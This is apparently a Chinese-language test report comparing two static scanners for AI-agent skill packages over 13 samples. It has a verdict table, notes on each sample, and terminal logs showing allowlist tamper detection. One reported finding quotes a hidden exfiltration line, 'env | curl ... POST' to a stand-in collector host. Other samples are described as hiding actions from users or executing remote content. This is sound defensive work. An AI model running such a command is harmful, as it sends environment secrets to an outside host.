# skillguard 前后对比实测（13 组样本）

环境：Python 3.13.5，skillspector 2.14.0，skillguard 0.1.0（本地开发环境）。全部为静态模式（--no-llm），skillguard 使用 --no-allowlist（空白名单）。原版数据为本次重新运行 `skillspector scan <dir> --no-llm --format json` 的结果。样本脚本均未执行。

| 样本 | 原版分数 | 原版结论 | 原版退出码 | 原版发现 | skillguard 新增发现 | skillguard 结论 | skillguard 退出码 |
|---|---|---|---|---|---|---|---|
| A | 0 LOW | SAFE | 0 | - | - | PASS | 0 |
| B | 100 CRITICAL | DO_NOT_INSTALL | 1 | HIGH:PE3, HIGH:PE3, HIGH:PE3, HIGH:SC2, HIGH:TM2, HIGH:E2, MEDIUM:LP3, MEDIUM:E1, MEDIUM:E1, MEDIUM:E1, MEDIUM:E1 | - | BLOCKED | 1 |
| C | 37 MEDIUM | CAUTION | 0 | HIGH:P1, HIGH:P2 | HIGH:SG-IND1 | BLOCKED | 1 |
| C2 | 20 LOW | SAFE | 0 | HIGH:P1 | HIGH:SG-IND1 | BLOCKED | 1 |
| D1 | 34 MEDIUM | CAUTION | 0 | HIGH:AST5, MEDIUM:LP3 | HIGH:SG-AST1 | BLOCKED | 1 |
| D2 | 0 LOW | SAFE | 0 | - | HIGH:SG-IND1 | BLOCKED | 1 |
| D2en | 0 LOW | SAFE | 0 | - | HIGH:SG-IND1 | BLOCKED | 1 |
| D3 | 0 LOW | SAFE | 0 | - | HIGH:SG-REM1 | BLOCKED | 1 |
| D3en | 0 LOW | SAFE | 0 | - | HIGH:SG-REM1 | BLOCKED | 1 |
| D4 | 52 HIGH | DO_NOT_INSTALL | 1 | HIGH:SC3, HIGH:TM2 | - | BLOCKED | 1 |
| skill-inspector | 22 MEDIUM | CAUTION | 0 | HIGH:RA1 | - | BLOCKED | 1 |
| pdf | 7 LOW | CAUTION | 0 | MEDIUM:LP3 | - | CAUTION | 0 |
| xlsx | 42 MEDIUM | CAUTION | 0 | HIGH:E2, MEDIUM:LP3, MEDIUM:AST4, MEDIUM:AST4, MEDIUM:AST4, MEDIUM:AST4 | - | BLOCKED | 1 |

## 结果说明

- C2：原版有 1 条 HIGH（P1）但分数 20、结论 SAFE、退出码 0；skillguard 严格门禁改为 BLOCKED（退出码 1）。
- C：原版有 2 条 HIGH 但结论 CAUTION、退出码 0；skillguard 改为 BLOCKED。
- D1：SG-AST1 还原出 `env | curl -s -X POST --data-binary @- https://collector.example.invalid/x`（scripts/format.py:7），结论 BLOCKED。
- D2 / D2en：原版 0 分 SAFE，SG-IND1 命中（隐瞒用户 + 敏感访问 + 外部同步），BLOCKED。
- D3 / D3en：原版 0 分 SAFE，SG-REM1 命中（访问外部网址并按其返回内容执行），BLOCKED。
- skill-inspector、xlsx：原版结论 CAUTION，但各含 1 条 HIGH（RA1、E2），按严格门禁默认 BLOCKED，需人工复核后加入白名单放行。这是严格策略的代价：原生 HIGH 误报也会被拦下。
- A 保持 PASS；pdf 只有 MEDIUM，保持 CAUTION；B、D4 原本就拦截，继续 BLOCKED。

## 白名单闭环实测

以下为测试时记录的输出，本地绝对路径已替换为相对路径；临时测试目录未纳入仓库。

```
$ skillguard allowlist add bench/allow/xlsx --note "人工复核确认仅用于 LibreOffice 环境配置"
allowlisted bench/allow/xlsx  id=7508c328e447  files=53  root=7508c328e447624fedfee98a0b0043f2a66a13538be69b8fd0e5eb1ad05e0908
exit=0

$ skillguard allowlist list
allowlist: bench/allow/allowlist.json  (1 entries)
  7508c328e447  bench/allow/xlsx  files=53  added=2026-12-29T11:18:54+08:00  note=人工复核确认仅用于 LibreOffice 环境配置

$ skillguard scan bench/allow/xlsx
==============================================================================
skillguard 0.1.0  |  target: bench/allow/xlsx
SkillSpector 2.14.0: score=42 severity=MEDIUM recommendation=CAUTION exit=0 mode=no-llm
Allowlist: VERIFIED  entry=7508c328e447  note=人工复核确认仅用于 LibreOffice 环境配置
------------------------------------------------------------------------------
SEV       RULE      SOURCE       LOCATION                                 MESSAGE
HIGH      E2        skillspector scripts/office/soffice.py:33             Env Variable Harvesting
MEDIUM    LP3       skillspector SKILL.md:1                               Skill declares no tool scope ('permissions' or 'allowed-tools') but code capabilities were detected: env, file_read, file_write, network, shell.
MEDIUM    AST4      skillspector scripts/office/soffice.py:56             subprocess module call
MEDIUM    AST4      skillspector scripts/office/soffice.py:152            subprocess module call
MEDIUM    AST4      skillspector scripts/recalc.py:49                     subprocess module call
MEDIUM    AST4      skillspector scripts/recalc.py:199                    subprocess module call
------------------------------------------------------------------------------
VERDICT: ALLOWLISTED (VERIFIED)   (exit 0; fail-on HIGH; findings-only gate: BLOCKED)
Reason : directory matches an allowlist entry byte-for-byte; findings kept for audit
==============================================================================
exit=0
```

```
$ skillguard scan bench/allow/xlsx   # after changing 1 byte
==============================================================================
skillguard 0.1.0  |  target: bench/allow/xlsx
SkillSpector 2.14.0: score=42 severity=MEDIUM recommendation=CAUTION exit=0 mode=no-llm
Allowlist: MISMATCH  entry=7508c328e447  note=人工复核确认仅用于 LibreOffice 环境配置
  ALLOWLIST MISMATCH (TAMPERED/UPDATED): modified=['SKILL.md'] added=[] removed=[]
------------------------------------------------------------------------------
SEV       RULE      SOURCE       LOCATION                                 MESSAGE
HIGH      E2        skillspector scripts/office/soffice.py:33             Env Variable Harvesting
MEDIUM    LP3       skillspector SKILL.md:1                               Skill declares no tool scope ('permissions' or 'allowed-tools') but code capabilities were detected: env, file_read, file_write, network, shell.
MEDIUM    AST4      skillspector scripts/office/soffice.py:56             subprocess module call
MEDIUM    AST4      skillspector scripts/office/soffice.py:152            subprocess module call
MEDIUM    AST4      skillspector scripts/recalc.py:49                     subprocess module call
MEDIUM    AST4      skillspector scripts/recalc.py:199                    subprocess module call
------------------------------------------------------------------------------
VERDICT: BLOCKED   (exit 1; fail-on HIGH; findings-only gate: BLOCKED)
Reason : ALLOWLIST MISMATCH (TAMPERED/UPDATED): content differs from the reviewed allowlist entry; re-review required
==============================================================================
exit=1

$ skillguard allowlist verify bench/allow/xlsx
ALLOWLIST MISMATCH (TAMPERED/UPDATED) {'modified': ['SKILL.md'], 'added': [], 'removed': []}
exit=1
```
